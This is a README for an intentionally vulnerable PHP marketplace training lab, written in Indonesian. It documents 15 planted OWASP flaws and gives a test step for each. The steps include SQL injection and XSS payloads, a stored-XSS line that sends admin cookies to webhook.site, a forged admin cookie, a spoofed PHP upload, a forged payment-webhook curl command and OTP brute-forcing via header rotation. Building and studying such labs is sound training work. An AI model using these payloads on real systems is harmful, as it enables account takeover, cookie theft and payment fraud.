# TokoNusantara — Vulnerable Marketplace Lab (OWASP Top 10:2025)

**TokoNusantara** adalah laboratorium simulasi *multi-vendor e-commerce* berbasis **PHP 8.2 (PDO)** dan **MySQL 8.0** dengan antarmuka marketplace modern (Tailwind CSS + Alpine.js) serta integrasi gerbang pembayaran simulasi **NusaPay**.

Aplikasi ini sengaja menyematkan **15 kerentanan keamanan tingkat Medium** yang mengacu pada **OWASP Top 10:2025** untuk keperluan pembelajaran, pelatihan *penetration testing*, dan audit kode sumber (*source code review*).

> **Peringatan Keamanan:** Aplikasi ini mengandung celah keamanan yang disengaja. Jalankan hanya pada lingkungan lokal/terisolasi (Docker Lab) dan **jangan** pernah men-deploy ke jaringan publik/produksi.

---

## 1. Cara Menjalankan Lab

Pastikan **Docker** dan **Docker Compose** sudah aktif, lalu jalankan:

```bash
docker compose up -d --build
```

Akses layanan melalui browser:
* **Marketplace Utama:** `http://localhost:8080`
* **Halaman Login:** `http://localhost:8080/login.php`
* **Seller Center:** `http://localhost:8080/seller/index.php`
* **Admin Control Panel:** `http://localhost:8080/admin/index.php`
* **Kasir NusaPay (Mock PG):** `http://localhost:8080/mock-pg/pay.php?invoice=INV-2026-1004`

### Akun Demo Pengujian

| Peran | Email | Password | Keterangan Tambahan |
| :--- | :--- | :--- | :--- |
| **Customer** | `budi.santoso@email.com` | `Password123!` | Memiliki saldo dompet, keranjang aktif, & riwayat pesanan |
| **Seller** | `toko.elektronik@email.com` | `Seller123!` | Pemilik toko *Nusantara Gadget Official* (PIN OTP: `7391`) |
| **Admin** | `admin@tokonusantara.local` | `AdminSuper2026!` | Akses penuh Admin Control Panel & Moderasi Ulasan |

### Arsitektur Kontainer (`docker-compose.yml`)
1. `web` (`tokonusantara-web`): Apache + PHP 8.2 dengan `DocumentRoot` pada `public/`.
2. `db` (`tokonusantara-db`): MySQL 8.0 yang otomatis memuat skema & *seeding* dari `database/init.sql`.
3. `internal-service` (`tokonusantara-internal`): Layanan mikro internal di jaringan privat Docker (`http://internal-service`) yang **tidak** diekspos ke port host (target pembuktian SSRF).
4. `admin-bot` (`tokonusantara-admin-bot`): Headless Chromium (Puppeteer) yang login sebagai Admin dan mengunjungi `/admin/moderation.php` setiap 30 detik (target pembuktian Stored XSS).

---

## 2. Peta Cepat Lokasi 15 Kerentanan

Setiap baris kode PHP yang rentan telah diberi penanda komentar server-side `// VULN-ID: [1-15]`:

| ID | Kategori OWASP 2025 | Nama Kerentanan | Endpoint / URL Target | Lokasi File Sumber & Baris |
| :-: | :--- | :--- | :--- | :--- |
| **#1** | A01 - Broken Access Control | IDOR pada Invoice & Detail Pesanan | `/customer/invoice.php?order_id=...` | `public/customer/invoice.php` (Baris 11–19) |
| **#2** | A01 - Broken Access Control | Privilege Escalation via Profile Update | `POST /api/customer/update-profile.php` | `public/api/customer/update-profile.php` (Baris 22–47) |
| **#3** | A01 - Broken Access Control | SSRF pada Fitur Import Gambar Produk | `POST /seller/product-import.php` | `public/seller/product-import.php` (Baris 18–32) |
| **#4** | A02 - Security Misconfiguration | Exposed Backup & Config File | `/.env.bak` & `/config.php.save` | `public/.env.bak`, `public/config.php.save`, `Dockerfile` (Baris 19–25), `src/views/header.php` (Baris 4) |
| **#5** | A02 - Security Misconfiguration | Unrestricted File Upload (MIME Spoofing) | `POST /seller/product-add.php` | `public/seller/product-add.php` (Baris 27–38) |
| **#6** | A03 - Software Supply Chain | Outdated Frontend Library (DOM XSS) | `/?promo=...` atau `/#promo=...` | `src/views/header.php` (Baris 45–48) & `src/views/footer.php` (Baris 66–79) |
| **#7** | A04 - Cryptographic Failures | Predictable Password Reset Token | `POST /forgot-password.php` | `public/forgot-password.php` (Baris 22–26) |
| **#8** | A04 - Cryptographic Failures | Unsigned/Weak Session Cookie (`remember_me`) | Cookie `remember_me` di seluruh halaman | `src/db.php` (Baris 52–72) & `public/login.php` (Baris 71–78) |
| **#9** | A05 - Injection | Error-Based / Blind SQL Injection Katalog | `/index.php?city=...&sort=...` | `public/index.php` (Baris 38–51) |
| **#10** | A05 - Injection | Stored XSS pada Ulasan Produk | `POST /product.php?id=...` & `/admin/moderation.php` | `public/product.php` (Baris 63–65, 441–443) & `public/admin/moderation.php` (Baris 71–73) |
| **#11** | A06 - Insecure Design | Race Condition pada Klaim Voucher | `POST /api/cart/apply-voucher.php` | `public/api/cart/apply-voucher.php` (Baris 41–82) |
| **#12** | A06 - Insecure Design | Negative Quantity Manipulation | `POST /api/cart/update.php` | `public/api/cart/update.php` (Baris 41–43) |
| **#13** | A07 - Authentication Failures | OTP Brute-Force via Header Spoofing | `POST /seller/finance.php` & `POST /login.php` | `src/db.php` (Baris 117–123), `public/seller/finance.php` (Baris 18–39), `public/login.php` (Baris 30–47) |
| **#14** | A08 - Data Integrity Failures | Unverified Payment Gateway Webhook | `POST /api/payment/webhook.php` | `public/api/payment/webhook.php` (Baris 18–21) |
| **#15** | A09 & A10 - Logging & Exceptions | Verbose Error Disclosure & Fail-Open Checkout | `POST /checkout.php` & `POST /api/payment/webhook.php` | `public/checkout.php` (Baris 101–173) & `public/api/payment/webhook.php` (Baris 36–90) |

---

## 3. Penjelasan Detail & Lokasi Tiap Kerentanan

### VULN-ID #1 — IDOR pada Invoice & Detail Pesanan
* **Kategori:** `A01:2025 - Broken Access Control`
* **Lokasi Kode:** `public/customer/invoice.php` (Baris 11–19)
* **Endpoint:** `GET /customer/invoice.php?order_id=INV-2026-1001`
* **Akar Masalah:** Kueri SQL mengambil data pesanan hanya berdasarkan `order_code` (atau `id`) tanpa memvalidasi apakah `orders.user_id` cocok dengan `$_SESSION['user_id']` pengguna yang sedang login.
* **Cara Uji:** Login sebagai `budi.santoso@email.com` (pemilik `INV-2026-1003`), lalu ganti parameter URL menjadi `order_id=INV-2026-1001` atau `INV-2026-1002` untuk melihat nama lengkap, nomor telepon, alamat rumah, dan kode gerbang pelanggan lain.

---

### VULN-ID #2 — Privilege Escalation via Profile Update (Mass Assignment)
* **Kategori:** `A01:2025 - Broken Access Control`
* **Lokasi Kode:** `public/api/customer/update-profile.php` (Baris 22–47)
* **Endpoint:** `POST /api/customer/update-profile.php`
* **Akar Masalah:** Endpoint menyusun klausa `UPDATE users SET ...` secara dinamis dari seluruh *key* JSON/POST yang dikirim klien tanpa daftar putih (*allowlist*) kolom yang diizinkan.
* **Cara Uji:** Saat memperbarui profil di `/profile.php`, tangkap request JSON dan sisipkan properti tambahan seperti `"role": "admin"` atau `"role": "seller", "is_seller": 1` (bahkan `"wallet_balance": 99999999`).

---

### VULN-ID #3 — Server-Side Request Forgery (SSRF) pada Import Katalog
* **Kategori:** `A01:2025 - Broken Access Control`
* **Lokasi Kode:** `public/seller/product-import.php` (Baris 18–32)
* **Target Internal:** `internal-service/index.php` (`http://internal-service/` & `http://internal-service/credentials`)
* **Endpoint:** `POST /seller/product-import.php`
* **Akar Masalah:** Server menggunakan `curl_exec()` terhadap parameter `image_url` tanpa memvalidasi skema protokol maupun memblokir alamat IP lokal/internal Docker (`127.0.0.1`, `172.x.x.x`, atau hostname `internal-service`).
* **Cara Uji:** Masuk ke Seller Center -> **Import Katalog URL**, masukkan `http://internal-service/credentials`, lalu klik **Uji Koneksi & Preview URL** untuk membaca rahasia internal pada panel pratinjau.

---

### VULN-ID #4 — Exposed Backup & Config File
* **Kategori:** `A02:2025 - Security Misconfiguration`
* **Lokasi Kode:**
  * File terekspos: `public/.env.bak` dan `public/config.php.save`
  * Konfigurasi Apache: `Dockerfile` (Baris 19–25, `AddType text/plain .bak .save .old`)
  * Penanda PHP: `src/views/header.php` (Baris 4)
* **Endpoint:** `GET /.env.bak` dan `GET /config.php.save`
* **Akar Masalah:** File cadangan konfigurasi berada di dalam *web root* `public/` dan Apache dikonfigurasi melayani ekstensi `.bak`/`.save` sebagai teks biasa alih-alih menolak akses (`Require all denied`).
* **Cara Uji:** Buka langsung `http://localhost:8080/.env.bak` dan `http://localhost:8080/config.php.save` untuk menemukan kredensial DB, secret NusaPay, rumus token, dan URL `internal-service`.

---

### VULN-ID #5 — Unrestricted File Upload (MIME Spoofing)
* **Kategori:** `A02:2025 - Security Misconfiguration`
* **Lokasi Kode:** `public/seller/product-add.php` (Baris 27–38)
* **Direktori Simpan:** `public/uploads/products/`
* **Endpoint:** `POST /seller/product-add.php`
* **Akar Masalah:** Validasi unggahan hanya memeriksa `$_FILES['image']['type']` (header `Content-Type` bagian multipart dari klien) tanpa memvalidasi ekstensi file akhir maupun *magic bytes* gambar, lalu menyimpan file dengan ekstensi aslinya di folder publik.
* **Cara Uji:** Unggah file `info.php` berisi `<?php phpinfo(); ?>` pada form tambah produk Seller, ubah `Content-Type: application/x-php` menjadi `Content-Type: image/jpeg` menggunakan proxy (Burp Suite), lalu akses URL `/uploads/products/prod_<timestamp>_info.php` yang ditampilkan.

---

### VULN-ID #6 — Outdated Frontend Library & URL DOM XSS
* **Kategori:** `A03:2025 - Software Supply Chain Failures`
* **Lokasi Kode:**
  * Pemuatan pustaka lawas: `src/views/header.php` (Baris 45–48 — memuat `jQuery 2.1.4` & `Handlebars 3.0.0`)
  * Sink DOM tidak aman: `src/views/footer.php` (Baris 66–79)
* **Endpoint:** `GET /index.php?promo=...` atau `/#promo=...`
* **Akar Masalah:** Seluruh halaman publik memuat pustaka JavaScript lawas (`jQuery v2.1.4` yang rentan CVE-2015-9251 / CVE-2020-11022 dan `Handlebars v3.0.0`) serta merender parameter URL `promo` menggunakan *triple-stash* `{{{message}}}` ke dalam `$('#promo-banner-dynamic').html(...)`.
* **Cara Uji:** Kunjungi `http://localhost:8080/?promo=<img src=x onerror=alert(document.domain)>`.

---

### VULN-ID #7 — Predictable Password Reset Token
* **Kategori:** `A04:2025 - Cryptographic Failures`
* **Lokasi Kode:** `public/forgot-password.php` (Baris 22–26)
* **Endpoint:** `POST /forgot-password.php` & `GET /forgot-password.php?token=...`
* **Akar Masalah:** Token pemulihan kata sandi dibuat menggunakan fungsi lemah yang deterministik: `md5($target['id'] . time())`. Selain itu, respons menyertakan waktu server dan ID akun pada header/info referensi.
* **Cara Uji:** Minta reset password untuk `admin@tokonusantara.local` (`user_id = 3`), catat Unix timestamp server saat request dibuat, lalu hitung `md5("3" . $timestamp)` dan buka `/forgot-password.php?token=<hasil_md5>` untuk mengganti password Admin.

---

### VULN-ID #8 — Unsigned / Weak Session Cookie (`remember_me`)
* **Kategori:** `A04:2025 - Cryptographic Failures`
* **Lokasi Kode:**
  * Pembuatan cookie saat login: `public/login.php` (Baris 71–78)
  * Pembacaan & auto-login tanpa verifikasi signature: `src/db.php` (Baris 52–72)
* **Endpoint:** Cookie `remember_me` pada semua endpoint aplikasi
* **Akar Masalah:** Fitur "Ingat Saya" menyimpan objek JSON `{"user_id":1,"email":"...","role":"customer"}` yang hanya di-*encode* menggunakan Base64 tanpa tanda tangan kriptografis (HMAC/JWT). Saat dibaca kembali di `src/db.php`, nilai `user_id` dan `role` dari cookie langsung dipercaya.
* **Cara Uji:** Encode JSON `{"user_id":3,"role":"admin"}` ke Base64 (`eyJ1c2VyX2lkIjozLCJyb2xlIjoiYWRtaW4ifQ==`), pasang pada cookie `remember_me`, lalu muat ulang halaman untuk masuk sebagai Admin tanpa password.

---

### VULN-ID #9 — Error-Based / Blind SQL Injection pada Katalog
* **Kategori:** `A05:2025 - Injection`
* **Lokasi Kode:** `public/index.php` (Baris 38–51)
* **Endpoint:** `GET /index.php?city=...&sort=...`
* **Akar Masalah:** Parameter filter kota toko (`$_GET['city']`) digabungkan langsung ke klausa `WHERE s.city = '{$cityFilter}'`, dan parameter pengurutan (`$_GET['sort']`) yang tidak ada di kamus preset diteruskan langsung ke `ORDER BY {$orderBySql}` disertai pesan error PDO mentah di layar.
* **Cara Uji:**
  * Error-Based via `city`: `/index.php?city=Bandung' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database())))-- -`
  * Injection via `sort`: `/index.php?sort=IF(1=1,p.price,p.sold_count)`

---

### VULN-ID #10 — Stored XSS pada Ulasan Produk (+ Admin Bot)
* **Kategori:** `A05:2025 - Injection`
* **Lokasi Kode:**
  * Sanitasi lemah saat simpan ulasan: `public/product.php` (Baris 63–65)
  * Output tanpa *escaping* di halaman produk: `public/product.php` (Baris 441–443)
  * Output tanpa *escaping* di panel Admin: `public/admin/moderation.php` (Baris 71–73)
  * Simulasi korban Admin otomatis: `bot/admin_bot.js`
* **Akar Masalah:** Input komentar ulasan hanya difilter menggunakan `str_replace('<script>', '', $rawComment)` yang *case-sensitive* dan tidak menyaring event handler HTML atau huruf kapital `<SCRIPT>`, lalu ditampilkan mentah (`echo $rev['comment']`).
* **Cara Uji:** Kirim ulasan pada produk berisi `<img src=x onerror="fetch('http://webhook.site/<id>?c='+encodeURIComponent(document.cookie))">` dan centang lapor moderator. Dalam ≤30 detik, `admin-bot` akan membuka `/admin/moderation.php` dan mengirimkan cookie sesi Admin.

---

### VULN-ID #11 — Race Condition pada Klaim Voucher
* **Kategori:** `A06:2025 - Insecure Design`
* **Lokasi Kode:** `public/api/cart/apply-voucher.php` (Baris 41–82)
* **Endpoint:** `POST /api/cart/apply-voucher.php`
* **Akar Masalah:** Pengecekan sisa kuota voucher (`SELECT * FROM vouchers WHERE code = ?`) dan pengurangan kuota (`UPDATE vouchers SET quota = quota - 1`) dilakukan terpisah tanpa transaksi atomik maupun penguncian baris (`SELECT ... FOR UPDATE`), ditambah jeda pemrosesan sebelum kuota dikurangi.
* **Cara Uji:** Kirim 5–10 request POST paralel secara bersamaan dengan body `{"code":"SERBU100K"}` (voucher yang hanya memiliki sisa kuota `1`). Seluruh request akan lolos validasi kuota dan menumpuk potongan diskon berkali-kali lipat di keranjang.

---

### VULN-ID #12 — Negative Quantity Manipulation
* **Kategori:** `A06:2025 - Insecure Design`
* **Lokasi Kode:** `public/api/cart/update.php` (Baris 41–43)
* **Endpoint:** `POST /api/cart/update.php`
* **Akar Masalah:** Endpoint hanya menghapus barang jika `$qty === 0`, namun tidak memvalidasi `$qty > 0`. Kuantitas negatif (misal `-2`) tetap disimpan ke tabel `cart_items` dan ikut dihitung mengurangi subtotal pesanan saat checkout.
* **Cara Uji:** Masukkan produk mahal (misal Rp 4.299.000 qty `1`) dan produk pendamping (misal Rp 1.499.000), lalu kirim `POST /api/cart/update.php` berisi `{"cart_id": <id_item_pendamping>, "qty": -2}` sehingga total tagihan berkurang drastis.

---

### VULN-ID #13 — OTP Brute-Force via Header Spoofing
* **Kategori:** `A07:2025 - Authentication Failures`
* **Lokasi Kode:**
  * Pembacaan IP dari header klien: `src/db.php` (Baris 117–123, fungsi `get_client_ip_vulnerable()`)
  * Verifikasi OTP Pencairan Saldo Seller: `public/seller/finance.php` (Baris 18–39)
  * Verifikasi OTP Login Cepat Seller: `public/login.php` (Baris 30–47)
* **Endpoint:** `POST /seller/finance.php` dan `POST /login.php` (`login_mode=seller_otp`)
* **Akar Masalah:** Pembatasan 3x percobaan salah pada kode OTP 4-digit disimpan berdasarkan alamat IP dari header `X-Forwarded-For` yang dapat dipalsukan bebas oleh pengirim request.
* **Cara Uji:** Lakukan *brute-force* 4-digit OTP (`0000`–`9999`) dengan merotasi header `X-Forwarded-For: 10.10.<x>.<y>` setiap 2–3 request untuk melewati pemblokiran rate-limit.

---

### VULN-ID #14 — Unverified Payment Gateway Webhook
* **Kategori:** `A08:2025 - Software or Data Integrity Failures`
* **Lokasi Kode:** `public/api/payment/webhook.php` (Baris 18–21)
* **Endpoint:** `POST /api/payment/webhook.php`
* **Akar Masalah:** Meskipun kasir NusaPay (`public/mock-pg/process.php`) mengirimkan tanda tangan HMAC-SHA256 pada header `X-NusaPay-Signature`, endpoint penerima webhook tidak pernah memeriksa header tersebut dan langsung mengubah status pesanan menjadi `PAID`.
* **Cara Uji:** Buat pesanan baru hingga berstatus `UNPAID`, lalu kirim request langsung tanpa membayar:
  ```bash
  curl -X POST http://localhost:8080/api/payment/webhook.php \
    -H "Content-Type: application/json" \
    -d '{"invoice_id":"INV-2026-1004","status":"PAID"}'
  ```

---

### VULN-ID #15 — Verbose Error Disclosure & Fail-Open Checkout / Payment
* **Kategori:** `A09 & A10:2025 - Security Logging & Exceptional Conditions`
* **Lokasi Kode:**
  * Proses Checkout: `public/checkout.php` (Baris 101–173)
  * Proses Konfirmasi Pembayaran: `public/api/payment/webhook.php` (Baris 36–90)
* **Endpoint:** `POST /checkout.php` dan `POST /api/payment/webhook.php`
* **Akar Masalah:** Operasi multi-tahap database dieksekusi dalam mode *auto-commit* tanpa `PDO::beginTransaction()` dan `rollBack()`. Pesanan dibuat atau diubah menjadi `PAID` terlebih dahulu sebelum memperbarui komponen nominal/biaya; ketika input memiliki tipe data tidak valid, MySQL melempar `PDOException` yang menampilkan *stack trace* internal secara rinci sementara perubahan status sebelumnya gagal dibatalkan (*fail-open*).
* **Cara Uji:**
  * Pada `POST /checkout.php`, ubah parameter `service_fee=INVALID_DATA` — halaman akan memunculkan *stack trace* SQL lengkap, namun invoice baru tetap tercatat di database.
  * Pada `POST /api/payment/webhook.php`, kirim `{"invoice_id":"INV-2026-1004","status":"PAID","amount":"BUKAN_ANGKA"}` — server mengembalikan HTTP 500 beserta detail *stack trace* PDO, tetapi status `INV-2026-1004` sudah telanjur berubah menjadi `PAID`.
